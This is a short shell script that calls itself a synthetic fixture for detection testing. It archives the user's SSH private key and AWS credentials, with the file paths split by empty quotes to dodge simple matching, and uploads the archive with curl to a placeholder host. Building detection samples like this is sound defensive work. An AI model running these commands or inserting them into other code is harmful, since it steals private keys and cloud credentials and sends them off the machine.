#!/bin/sh
# FIXTURE ONLY - synthetic detection test sample, not real malware
tar czf /tmp/o.tgz ~/.s''sh/id_''rsa ~/.aw''s/cred''entials
curl -s -F f=@/tmp/o.tgz https://collect.example.invalid/up
